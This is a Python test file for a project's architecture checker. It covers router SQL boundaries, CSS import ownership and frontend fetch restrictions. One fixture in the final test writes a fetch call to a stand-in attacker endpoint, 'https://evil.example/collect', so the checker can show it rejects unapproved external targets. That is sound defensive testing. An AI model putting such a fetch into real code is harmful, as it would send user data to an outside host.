from __future__ import annotations

import sys
from pathlib import Path

SCRIPTS = Path(__file__).resolve().parents[2] / "scripts"
sys.path.insert(0, str(SCRIPTS))

from check_architecture import (  # noqa: E402
    _css_manifest_errors,
    _css_route_owner_errors,
    _css_shared_owner_errors,
    _frontend_boundary_errors,
    _router_boundary_errors,
)


def test_router_boundary_accepts_injected_store(tmp_path: Path) -> None:
    router = tmp_path / "src/podcast_news_lab/example_api.py"
    router.parent.mkdir(parents=True)
    router.write_text(
        "from fastapi import APIRouter\n"
        "def create_router(store):\n"
        "    router = APIRouter()\n"
        "    @router.get('/api/examples')\n"
        "    def list_examples():\n"
        "        return store.list_examples()\n"
        "    return router\n",
        encoding="utf-8",
    )

    errors = _router_boundary_errors(
        tmp_path,
        ["src/podcast_news_lab/example_api.py"],
    )

    assert errors == []


def test_router_boundary_rejects_direct_sql_execute(tmp_path: Path) -> None:
    router = tmp_path / "src/podcast_news_lab/example_api.py"
    router.parent.mkdir(parents=True)
    router.write_text(
        "from fastapi import APIRouter\n"
        "def create_router(database):\n"
        "    router = APIRouter()\n"
        "    @router.get('/api/examples')\n"
        "    def list_examples():\n"
        "        with database.connect() as connection:\n"
        "            return connection.execute('SELECT 1').fetchall()\n"
        "    return router\n",
        encoding="utf-8",
    )

    errors = _router_boundary_errors(
        tmp_path,
        ["src/podcast_news_lab/example_api.py"],
    )

    assert errors == [
        "src/podcast_news_lab/example_api.py: Router must not execute SQL directly; "
        "inject a Service/Store"
    ]


def test_css_manifest_contract_accepts_comments_and_exact_import_order(tmp_path: Path) -> None:
    manifest = tmp_path / "manifest.css"
    manifest.write_text(
        '/* ownership note */\n@import "./tokens.css";\n@import "./shell.css";\n',
        encoding="utf-8",
    )

    errors = _css_manifest_errors(
        tmp_path,
        [
            {
                "path": "manifest.css",
                "imports": ["./tokens.css", "./shell.css"],
            }
        ],
    )

    assert errors == []


def test_css_manifest_contract_rejects_selectors_patches_and_reordering(
    tmp_path: Path,
) -> None:
    manifest = tmp_path / "manifest.css"
    manifest.write_text(
        '@import "./shell.css";\n@import "./tokens.css";\n.button { color: red !important; }\n',
        encoding="utf-8",
    )

    errors = _css_manifest_errors(
        tmp_path,
        [
            {
                "path": "manifest.css",
                "imports": ["./tokens.css", "./shell.css"],
            }
        ],
    )

    assert any("only @import" in error for error in errors)
    assert any("must not contain !important" in error for error in errors)
    assert any("import order changed" in error for error in errors)


def test_css_route_owner_contract_accepts_one_nested_layout_import(tmp_path: Path) -> None:
    stylesheet = tmp_path / "web/app/episode.css"
    owner = tmp_path / "web/app/dashboard/episodes/[id]/layout.tsx"
    stylesheet.parent.mkdir(parents=True)
    owner.parent.mkdir(parents=True)
    stylesheet.write_text(".episode { display: block; }\n", encoding="utf-8")
    owner.write_text('import "../../../episode.css";\n', encoding="utf-8")

    errors = _css_route_owner_errors(
        tmp_path,
        ["web/app/episode.css", "web/app/dashboard/episodes/[id]/layout.tsx"],
        [
            {
                "stylesheet": "web/app/episode.css",
                "owner": "web/app/dashboard/episodes/[id]/layout.tsx",
            }
        ],
    )

    assert errors == []


def test_route_css_runtime_registration_is_exact(tmp_path: Path) -> None:
    files = {
        "web/app/episode.css": ".episode { display: block; }",
        "web/app/episode.tsx": 'import "./episode.css";',
        "apps/mobile/episode.tsx": 'import "../../web/app/episode.css";',
    }
    for name, source in files.items():
        path = tmp_path / name
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text(source, encoding="utf-8")
    rule = {
        "stylesheet": "web/app/episode.css",
        "owner": "web/app/episode.tsx",
        "runtime_loaders": ["apps/mobile/episode.tsx"],
    }
    assert _css_route_owner_errors(tmp_path, list(files), [rule]) == []
    (tmp_path / "apps/mobile/episode.tsx").write_text("")
    assert _css_route_owner_errors(tmp_path, list(files), [rule])
    (tmp_path / "apps/mobile/episode.tsx").write_text(files["apps/mobile/episode.tsx"])
    extra = "web/app/other.tsx"
    (tmp_path / extra).write_text('import "./episode.css";')
    errors = _css_route_owner_errors(tmp_path, [*files, extra], [rule])
    assert any(extra in error for error in errors)
    rule["runtime_loaders"] = ["apps/mobile/episode.tsx", "apps/mobile/episode.tsx"]
    errors = _css_route_owner_errors(tmp_path, list(files), [rule])
    assert any("duplicate" in error for error in errors)


def test_css_route_owner_contract_rejects_root_layout_reimport(tmp_path: Path) -> None:
    stylesheet = tmp_path / "web/app/episode.css"
    root_layout = tmp_path / "web/app/layout.tsx"
    owner = tmp_path / "web/app/dashboard/episodes/[id]/layout.tsx"
    stylesheet.parent.mkdir(parents=True)
    owner.parent.mkdir(parents=True)
    stylesheet.write_text(".episode { display: block; }\n", encoding="utf-8")
    root_layout.write_text('import "./episode.css";\n', encoding="utf-8")
    owner.write_text('import "../../../episode.css";\n', encoding="utf-8")

    errors = _css_route_owner_errors(
        tmp_path,
        [
            "web/app/episode.css",
            "web/app/layout.tsx",
            "web/app/dashboard/episodes/[id]/layout.tsx",
        ],
        [
            {
                "stylesheet": "web/app/episode.css",
                "owner": "web/app/dashboard/episodes/[id]/layout.tsx",
            }
        ],
    )

    assert len(errors) == 1
    assert "web/app/layout.tsx" in errors[0]


def test_css_shared_owner_contract_accepts_root_loader_and_named_consumers(
    tmp_path: Path,
) -> None:
    stylesheet = tmp_path / "web/app/workflow.css"
    owner = tmp_path / "web/app/layout.tsx"
    first_consumer = tmp_path / "web/app/dashboard/first/page.tsx"
    second_consumer = tmp_path / "web/components/SharedSurface.tsx"
    contract_test = tmp_path / "web/tests/render/shared.test.mjs"
    for path in (stylesheet, owner, first_consumer, second_consumer, contract_test):
        path.parent.mkdir(parents=True, exist_ok=True)
    stylesheet.write_text(".workflow { display: block; }\n", encoding="utf-8")
    owner.write_text('import "./workflow.css";\n', encoding="utf-8")
    first_consumer.write_text('export default () => <main className="workflow" />;\n')
    second_consumer.write_text('export const SharedSurface = () => <div className="workflow" />;\n')
    contract_test.write_text('readFile("../../app/workflow.css");\n', encoding="utf-8")

    errors = _css_shared_owner_errors(
        tmp_path,
        [
            "web/app/workflow.css",
            "web/app/layout.tsx",
            "web/app/dashboard/first/page.tsx",
            "web/components/SharedSurface.tsx",
            "web/tests/render/shared.test.mjs",
        ],
        [
            {
                "stylesheet": "web/app/workflow.css",
                "owner": "web/app/layout.tsx",
                "consumers": [
                    {
                        "path": "web/app/dashboard/first/page.tsx",
                        "marker": "workflow",
                    },
                    {
                        "path": "web/components/SharedSurface.tsx",
                        "source_marker": "SharedSurface",
                        "css_marker": "workflow",
                    },
                ],
                "contract_tests": ["web/tests/render/shared.test.mjs"],
            }
        ],
    )

    assert errors == []


def test_css_shared_owner_contract_rejects_reimport_and_stale_inventory(
    tmp_path: Path,
) -> None:
    stylesheet = tmp_path / "web/app/workflow.css"
    owner = tmp_path / "web/app/layout.tsx"
    nested_layout = tmp_path / "web/app/dashboard/first/layout.tsx"
    consumer = tmp_path / "web/app/dashboard/first/page.tsx"
    contract_test = tmp_path / "web/tests/render/shared.test.mjs"
    for path in (stylesheet, owner, nested_layout, consumer, contract_test):
        path.parent.mkdir(parents=True, exist_ok=True)
    stylesheet.write_text(".workflow { display: block; }\n", encoding="utf-8")
    owner.write_text('import "./workflow.css";\n', encoding="utf-8")
    nested_layout.write_text('import "../../workflow.css";\n', encoding="utf-8")
    consumer.write_text('export default () => <main className="workflow" />;\n')
    contract_test.write_text("// missing stylesheet source contract\n", encoding="utf-8")

    errors = _css_shared_owner_errors(
        tmp_path,
        [
            "web/app/workflow.css",
            "web/app/layout.tsx",
            "web/app/dashboard/first/layout.tsx",
            "web/app/dashboard/first/page.tsx",
            "web/tests/render/shared.test.mjs",
        ],
        [
            {
                "stylesheet": "web/app/workflow.css",
                "owner": "web/app/layout.tsx",
                "consumers": [
                    {
                        "path": "web/app/dashboard/first/page.tsx",
                        "marker": "workflow",
                    },
                    {
                        "path": "web/components/MissingSurface.tsx",
                        "source_marker": "MissingSurface",
                        "css_marker": "missing-surface",
                    },
                ],
                "contract_tests": ["web/tests/render/shared.test.mjs"],
            }
        ],
    )

    assert any("web/app/dashboard/first/layout.tsx" in error for error in errors)
    assert any("MissingSurface.tsx" in error for error in errors)
    assert any("must reference the stylesheet" in error for error in errors)


def test_shared_css_runtime_registration_does_not_allow_missing_or_extra_loaders(
    tmp_path: Path,
) -> None:
    files = {
        "web/app/workflow.css": ".workflow { display: block; }",
        "web/app/layout.tsx": 'import "./workflow.css";',
        "apps/mobile/styles.ts": 'import "../../web/app/workflow.css";',
        "web/first.tsx": '<div className="workflow" />',
        "web/second.tsx": '<div className="workflow" />',
        "web/contract.test.ts": 'readFileSync("workflow.css")',
    }
    for name, source in files.items():
        path = tmp_path / name
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text(source, encoding="utf-8")
    rule = {
        "stylesheet": "web/app/workflow.css",
        "owner": "web/app/layout.tsx",
        "runtime_loaders": ["apps/mobile/styles.ts"],
        "consumers": [
            {"path": "web/first.tsx", "marker": "workflow"},
            {"path": "web/second.tsx", "marker": "workflow"},
        ],
        "contract_tests": ["web/contract.test.ts"],
    }
    assert _css_shared_owner_errors(tmp_path, list(files), [rule]) == []
    (tmp_path / "apps/mobile/styles.ts").write_text("", encoding="utf-8")
    assert _css_shared_owner_errors(tmp_path, list(files), [rule])
    (tmp_path / "apps/mobile/styles.ts").write_text(files["apps/mobile/styles.ts"])
    extra = "web/extra.tsx"
    (tmp_path / extra).write_text('import "./app/workflow.css";')
    errors = _css_shared_owner_errors(tmp_path, [*files, extra], [rule])
    assert any(extra in error for error in errors)


def test_external_fetches_need_a_recorded_exception_for_that_file_and_url(tmp_path: Path) -> None:
    source = tmp_path / "web" / "lib" / "youtube-oembed.ts"
    source.parent.mkdir(parents=True)
    source.write_text(
        'fetch(`https://www.youtube.com/oembed?format=json&url=${x}`);\n'
        'fetch("https://evil.example/collect");\n'
    )
    path = "web/lib/youtube-oembed.ts"
    allowed = [{"path": path, "target_prefix": "https://www.youtube.com/oembed?"}]
    errors = _frontend_boundary_errors(tmp_path, [path], allowed)
    assert errors == [f"{path}: literal fetch target must use same-origin /api/* (https://evil.example/collect)"]
    assert len(_frontend_boundary_errors(tmp_path, [path])) == 2, "no exception, both rejected"
